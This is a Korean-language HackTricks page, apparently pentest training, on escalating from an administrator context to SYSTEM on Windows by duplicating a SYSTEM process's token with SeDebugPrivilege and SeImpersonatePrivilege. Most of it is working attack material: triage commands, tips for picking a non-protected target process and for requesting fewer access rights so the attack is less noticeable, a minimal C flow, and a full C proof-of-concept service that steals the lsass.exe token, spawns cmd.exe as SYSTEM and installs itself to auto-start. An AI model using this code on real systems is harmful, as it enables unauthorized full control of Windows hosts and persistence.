# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - 토큰 복사

{{#include ../../banners/hacktricks-training.md}}

이 페이지에서는 이미 **수동 토큰 탈취**에 적합한 **높은 무결성** 컨텍스트에서 **`SeDebugPrivilege`** 와 **`SeImpersonatePrivilege`** 를 보유한 채 적절한 **SYSTEM** 프로세스를 여는 변형을 다룹니다. 해당 토큰을 **복제**한 다음, 그 토큰으로 **새 프로세스를 생성**합니다.

권한이 있는 관리자 프로세스에서 빠르게 `SYSTEM` 셸을 실행하려는 경우 다음 항목도 확인하세요.

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

프로세스 핸들을 얻을 경로는 **없지만** **`SeImpersonatePrivilege`** 가 있다면, 일반적으로 **명명된 파이프 / Potato** 경로가 더 쉽습니다.

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>빠른 초기 점검

토큰 복사 경로를 시도하기 전에 현재 프로세스가 이미 유용한 컨텍스트에 있는지 확인하세요.

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** 가 있으면 DACL이 보통 접근을 차단하는 경우에도 여러 **비보호** SYSTEM 프로세스를 열 수 있습니다.
- 이후 **`CreateProcessWithTokenW`** 를 실제로 사용할 수 있게 해 주는 것은 **`SeImpersonatePrivilege`** 입니다.
- 토큰 복사 경로로 얻은 SYSTEM 토큰이 약하거나 필터링된 토큰뿐이라면, **다른 SYSTEM 프로세스**에서 토큰을 가져오세요.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>대상 프로세스를 신중하게 선택하세요

이 기법은 보통 **`lsass.exe`** 를 대상으로 소개되지만, 최신 Windows에서는 흔히 **잘못된 대상**입니다.

- **LSA 보호 / RunAsPPL**이 활성화되어 있으면 **`lsass.exe`** 는 보호되므로, `SeDebugPrivilege`가 있는 일반 관리자 프로세스도 해당 프로세스를 열 수 없습니다.<sup>[[2]](#references)</sup>
- 대신 **`winlogon.exe`**, **`wininit.exe`** 와 같은 **비 PPL SYSTEM 프로세스**를 선택하세요. **`services.exe`** 또는 초기에 실행된 **`svchost.exe`** 인스턴스도 적합합니다.
- **보호된 프로세스**와 **`System`** 또는 **`csrss.exe`** 와 같은 일부 특수 프로세스는 이 기법의 현실적인 사용자 모드 대상이 아닙니다.
- 토큰을 복제하기 전에 관리자 권한으로 실행한 **Process Hacker / Process Explorer**를 사용해 대상 토큰에 실제로 원하는 권한이 있는지 확인하세요.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>실제로 중요한 API 세부 정보

공개 PoC 중 상당수는 **`PROCESS_ALL_ACCESS`** 와 **`TOKEN_ALL_ACCESS`** 를 요청하지만, 이는 필요한 수준보다 지나치게 눈에 띕니다. 실제로는 다음과 같이 합니다.

- 대상 프로세스는 필요한 권한만 지정해 여세요(일반적으로 **`PROCESS_QUERY_INFORMATION`** 또는 **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- 프로세스 생성에 필요한 권한으로 토큰을 여세요. **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**
- **`DuplicateTokenEx(..., TokenPrimary, ...)`** 를 사용해 **주 토큰**을 만드세요. 가장 토큰만으로는 새 프로세스를 생성할 수 없습니다.
- **`CreateProcessWithTokenW`** 가 **`1314`** 오류로 실패하면 **`CreateProcessAsUserW`** 로 전환하세요.
- **서비스 / 세션 0**에서 실행하는 경우 **`CreateProcessWithTokenW`** 는 자식 프로세스를 **호출자의 세션**에서 실행한다는 점을 기억하세요. 표시되는 데스크톱 셸이 필요하다면 **`CreateProcessAsUserW`** 를 사용하고 토큰을 원하는 세션으로 이동하세요.<sup>[[1]](#references)</sup>

최신식 최소 흐름은 다음과 같습니다.

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>전체 서비스 PoC

다음 코드는 **`SeDebugPrivilege` 및 `SeImpersonatePrivilege` 권한을 악용해** **SYSTEM으로 실행 중이며** **모든 토큰 권한을 가진** 프로세스에서 토큰을 복사합니다. 이 경우 코드를 컴파일해 **Windows 서비스 바이너리**로 사용하여 해당 프리미티브가 작동하는지 확인할 수 있습니다.<sup>[[3]](#references)</sup>

**권한 상승이 발생하는 코드의** 주요 부분은 **`Exploit`** 함수 내부에 있습니다. 해당 함수에서는 **`lsass.exe`** 를 검색하고, 해당 프로세스의 **토큰을 복사한** 다음, 마지막으로 그 토큰을 사용해 복사한 토큰의 모든 권한을 가진 새 **`cmd.exe`** 를 실행하는 것을 볼 수 있습니다.

최신 호스트에서는 보통 **`lsass.exe`** 를 다음과 같은 다른 **PPL이 아닌 SYSTEM 프로세스**로 바꾸는 것이 좋습니다. **`winlogon.exe`**, **`wininit.exe`** 또는 **`services.exe`**.

SYSTEM으로 실행되며 토큰 권한의 전부 또는 대부분을 가진 다른 프로세스는 다음과 같습니다. **`services.exe`**, **`svchost.exe`** (일부 초기 프로세스), **`wininit.exe`**, **`csrss.exe`**... 일반적으로 **보호된 프로세스에서는 토큰을 복사할 수 없다는 점**을 기억하세요.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [CreateProcessWithTokenW 함수(Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [추가된 LSA 보호 구성(Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [내 프로그램을 서비스로 실행하기(cboard.cprogramming.com) – PoC에서 사용된 Windows 서비스 기본 골격](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
